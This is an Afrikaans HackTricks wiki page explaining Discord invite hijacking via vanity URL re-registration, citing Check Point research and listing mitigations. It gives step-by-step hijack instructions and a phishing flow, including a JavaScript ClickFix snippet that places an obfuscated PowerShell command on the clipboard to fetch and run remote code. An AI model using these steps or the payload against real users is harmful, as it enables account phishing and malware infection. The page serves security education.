# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Discord-uitnodigingskaping

{{#include ../../banners/hacktricks-training.md}}

Discord-uitnodigingskaping misbruik die hergebruikreëls vir pasgemaakte skakelname: ’n verstreke tydelike uitnodigingskode, of ’n geskrapte permanente kode wat slegs uit kleinletters en syfers bestaan, kan as ’n pasgemaakte skakelnaam op ’n bediener met Vlak 3-Boost geregistreer word. ’n Pasgemaakte skakelnaam kan eweneens beskikbaar raak wanneer die oorspronklike bediener sy Vlak 3-Boost verloor; vir ’n tydelike uitnodiging met hoofletters kan ’n aanvaller die skakelnaam in kleinletters vooraf registreer terwyl die gewone uitnodiging aktief bly, maar die herleiding begin eers nadat daardie uitnodiging verval het.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Uitnodigingstipes en kapingsrisiko

Die waargenome risiko verskil volgens uitnodigingstipe:<sup>[[1]](#references)[[2]](#references)</sup>

| Uitnodigingstipe           | Vatbaar vir kaping? | Voorwaarde / opmerkings                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Tydelike uitnodigingskakel | ✅          | Ná verstryking word die kode beskikbaar en kan ’n bediener met Boost dit weer as ’n pasgemaakte URL registreer. |
| Permanente uitnodigingskakel | ⚠️          | As dit geskrap word en slegs uit kleinletters en syfers bestaan, kan die kode weer beskikbaar raak.        |
| Pasgemaakte skakelnaam    | ✅          | As die oorspronklike bediener sy Vlak 3-Boost verloor, word sy pasgemaakte uitnodiging beskikbaar vir nuwe registrasie.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Uitbuitingstappe

1. Verkenning
   - Monitor openbare bronne (forums, sosiale media, Telegram-kanale) vir uitnodigingskakels wat by die patroon `discord.gg/{code}` of `discord.com/invite/{code}` pas.<sup>[[1]](#references)</sup>
   - Versamel uitnodigingskodes van belang (tydelik of met ’n pasgemaakte skakelnaam).<sup>[[1]](#references)</sup>
2. Voorafregistrasie
   - Skep of gebruik ’n bestaande Discord-bediener met Vlak 3-Boost-voorregte.<sup>[[1]](#references)[[2]](#references)</sup>
   - Probeer om die teikenkode toe te wys onder **Bedienerinstellings → Pasgemaakte URL**. Indien dit aanvaar word, word die kode deur die kwaadwillige bediener gereserveer.<sup>[[1]](#references)</sup>
3. Aktivering van die kaping
   - Vir tydelike uitnodigings, wag totdat die oorspronklike uitnodiging verval (of skrap dit handmatig as jy die bron beheer).<sup>[[1]](#references)</sup>
   - Vir kodes wat hoofletters bevat, kan die kleinlettervariant onmiddellik opgeëis word, hoewel herleiding eers ná vervaldatum geaktiveer word.<sup>[[1]](#references)</sup>
4. Stille herleiding
   - Gebruikers wat die ou skakel besoek, word naatloos na die aanvallerbeheerde bediener gestuur sodra die kaping aktief is.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Uitvissing via ’n Discord-bediener

1. Beperk bedienerkanale sodat slegs ’n **#verify** -kanaal sigbaar is.<sup>[[1]](#references)</sup>
2. Ontplooi ’n bot (bv. **Safeguard#0786**) om nuwe lede te vra om via OAuth2 te verifieer.<sup>[[1]](#references)</sup>
3. Die bot herlei gebruikers na ’n uitvissingwebwerf (bv. `captchaguard.me`) onder die voorwendsel van ’n CAPTCHA- of verifikasiestap.<sup>[[1]](#references)</sup>
4. Implementeer die **ClickFix** -UX-truuk:<sup>[[1]](#references)</sup>
   - Vertoon ’n foutboodskap vir die CAPTCHA.
   - Lei gebruikers om die **Win+R** -dialoogvenster oop te maak, ’n voorafgelaaide PowerShell-opdrag te plak en Enter te druk.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Voorbeeld van ClickFix-knipbordinspuiting

Die veldtog het JavaScript gebruik om ’n kwaadwillige PowerShell-opdrag na die knipbord te kopieer:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Hierdie benadering vermy direkte lêeraflaaie en benut bekende koppelvlakelemente om gebruikers se agterdog te verminder.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Versagtingsmaatreëls

- Verkies permanente uitnodigingskakels en verseker dat die kode minstens een hoofletter bevat; geskrapte permanente kodes wat hoofletters bevat, kan nie as pasgemaakte skakels hergebruik word nie.<sup>[[1]](#references)</sup>
- Verander uitnodigingskodes gereeld en herroep ou skakels.
- Monitor die status van Discord-bedienerversterkings en aansprake op pasgemaakte URL’s.<sup>[[1]](#references)[[2]](#references)</sup>
- Leer gebruikers om die egtheid van bedieners te verifieer en te vermy om opdragte uit te voer wat vanaf die knipbord geplak is.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Van vertroue tot bedreiging: Gekapte Discord-uitnodigings gebruik vir multistadium-aflewering van wanware](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Pasgemaakte uitnodigingskakel – Discord-ondersteuning](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
